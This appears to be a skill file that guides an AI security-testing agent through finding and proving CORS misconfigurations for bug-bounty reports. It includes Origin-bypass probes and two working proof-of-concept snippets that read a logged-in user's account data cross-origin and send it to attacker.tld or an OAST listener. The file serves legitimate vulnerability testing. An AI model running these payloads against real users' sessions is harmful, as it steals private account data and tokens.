---
name: cors_misconfiguration
description: CORS misconfiguration — reflected, null, and badly-validated origins with credentials, trusted-subdomain chains, and proving cross-origin reads of authenticated data
---

# CORS Misconfiguration

CORS only matters when a browser will send the victim's credentials **and** let
an attacker origin read the response. The bug is real when an endpoint returns
sensitive, user-specific data and responds to an attacker-controllable origin with
`Access-Control-Allow-Origin: <that origin>` plus
`Access-Control-Allow-Credentials: true`.

## Attack surface

- Authenticated JSON APIs: `/api/me`, `/api/user`, `/account`, `/settings`, token or API-key endpoints, CSRF-token endpoints, GraphQL.
- Cookie-authenticated endpoints. (Bearer-token APIs read from `localStorage` are not exposed by CORS alone — the browser does not attach the token.)
- Subdomains and legacy hosts sharing a parent-domain cookie.
- Internal/intranet apps reachable from the victim's browser (CORS with `null` or wildcard on intranet = data theft from inside).

## Detection — probe and signal

Send each request with the victim-style cookie of **your** account and read the
response headers. Use `repeat_request` on a captured authenticated request and
change only `Origin`.

| `Origin` sent | Vulnerable response |
|---|---|
| `https://attacker.tld` | `ACAO: https://attacker.tld` + `ACAC: true` — arbitrary reflection |
| `null` | `ACAO: null` + `ACAC: true` — exploitable from sandboxed iframe / `data:` |
| `https://target.com.attacker.tld` | reflected — suffix/regex check (`startsWith`/unanchored) |
| `https://attackertarget.com` | reflected — `endsWith("target.com")` without the dot |
| `https://target.com_.attacker.tld`, `https://target.com%60.attacker.tld`, `https://target.com}.attacker.tld` | reflected — weak regex with special characters (browser-dependent: Safari accepts some of these in hostnames) |
| `http://target.com` (scheme downgrade) | reflected — HTTP origin trusted; any MitM/HTTP page can read |
| `https://anything.target.com` | reflected — all subdomains trusted → find XSS or takeover on any subdomain (see `subdomain_takeover`) |
| `https://target.com.evil` / with port `https://target.com:1337` | reflected |
| (no Origin) | `ACAO: *` with `ACAC: true` is rejected by browsers — not exploitable; `ACAO: *` without credentials only matters for unauthenticated-but-sensitive data (intranet) |

Also check preflighted methods: send `OPTIONS` with `Access-Control-Request-Method: PUT`
and `Access-Control-Request-Headers: authorization,content-type`; reflected
`Access-Control-Allow-Headers`/`Methods` with credentials widens what can be done
(state-changing calls, not just reads).

Cache interplay: if `ACAO` is reflected but `Vary: Origin` is missing on a
cacheable response, the reflected header can be cached for other users
(cache poisoning / DoS — see `cache_poisoning`).

## Exploit

Host on an origin the server trusts (your domain, a sandboxed iframe for `null`,
or a subdomain you control through XSS/takeover):

```html
<script>
fetch("https://target.com/api/me", {credentials: "include"})
  .then(r => r.text())
  .then(t => fetch("https://attacker.tld/c", {method: "POST", body: t}));
</script>
```

`null` origin:

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>
fetch('https://target.com/api/me',{credentials:'include'}).then(r=>r.text())
.then(t=>location='https://attacker.tld/c?d='+encodeURIComponent(t))</script>"></iframe>
```

Cookie reality check: modern browsers default cookies to `SameSite=Lax`, which
are **not** sent on cross-site `fetch`. The exploit needs the session cookie to
be `SameSite=None; Secure`, or the attacker origin to be same-site (a subdomain
of the target). Check the `Set-Cookie` attributes before claiming impact.
Safari and Firefox block third-party cookies by default even with
`SameSite=None`; Chrome still sends them. Say which browsers the PoC works in.

Running the PoC from the sandbox: exfiltrate to an interactsh host
(`https://<id>.oast.fun/c`) instead of `attacker.tld`, save the page under
`/workspace/pocs/`, serve it with `python3 -m http.server 8088 -d /workspace/pocs`
and open `http://127.0.0.1:8088/cors.html` in the browser tool while logged in
as the victim account. That proves arbitrary reflection (the server must
reflect `http://127.0.0.1:8088`). For a regex bypass that only accepts a
specific shape (`target.com.attacker.tld`), you cannot host that origin from
the sandbox: prove the header pair with `repeat_request`, show the browser PoC
with a reflected origin if any, and state the domain an attacker would
register.

Variants: `search_payload_reference(query="origin reflection regex bypass", topic="cors")`.

## Real-world patterns

`search_disclosed_reports(query="cors credentials", vuln_class="cors")`:

- Zomato #426165, Semrush #235200, Showmax #910711 — reflected origins with credentials exposing account data.
- LocalTapiola #688567 — CORS let an attacker read password, authorization token and customer details.
- DoD #768151 — bypassing an origin check to reach sensitive data.
- MetaMask #2585855 — missing line terminator in an allowed-origins regex enabled origin spoofing.
- Automattic #591302 — cached reflected `ACAO` caused denial of service of the WP-JSON API.

## Proof standard

- A working PoC page hosted on an attacker origin (or `null` sandbox) that, in a real browser logged in as **your victim account**, reads and exfiltrates that account's sensitive data. Run it in the browser tool and capture the exfiltrated body on your listener.
- Show the request/response pair with the attacker `Origin`, the `ACAO`/`ACAC` headers, and the session cookie's `SameSite` attribute.
- Name the data read (token, PII, CSRF token) — impact is the data, not the header.

## Anti-patterns

- Reporting `ACAO: *` (cannot carry credentials).
- Reflected origin on an endpoint that returns public or non-user-specific data.
- Reflected origin with credentials where the session cookie is `SameSite=Lax/Strict` and the attacker origin is cross-site — the browser won't send it. Say so, or find a same-site origin.
- Bearer-token APIs where the token lives in JS memory/localStorage.
- A curl request showing the header and nothing else. Triage wants the browser PoC.

## Tells from disclosed reports

- **WordPress `/wp-json` reflects any Origin with `ACAC: true` by default.** It was reported against Yelp, MTN and Sifchain and closed informative/$0 because the data is public. Only report it if an authenticated route returns private data.
- **Reflection on an endpoint with no data.** SockJS `/info` reflects the origin, but its body is only entropy; $0 (Stripo). Always read the response body before writing it up.
- **Paid bypasses were suffix/prefix checks.** `endsWith("zomato.com")` without the dot accepts `notzomato.com` (Zomato $550, #168574); prefix checks accept `target.org.evil.com` (UPchieve). Test both with a registrable lookalike.
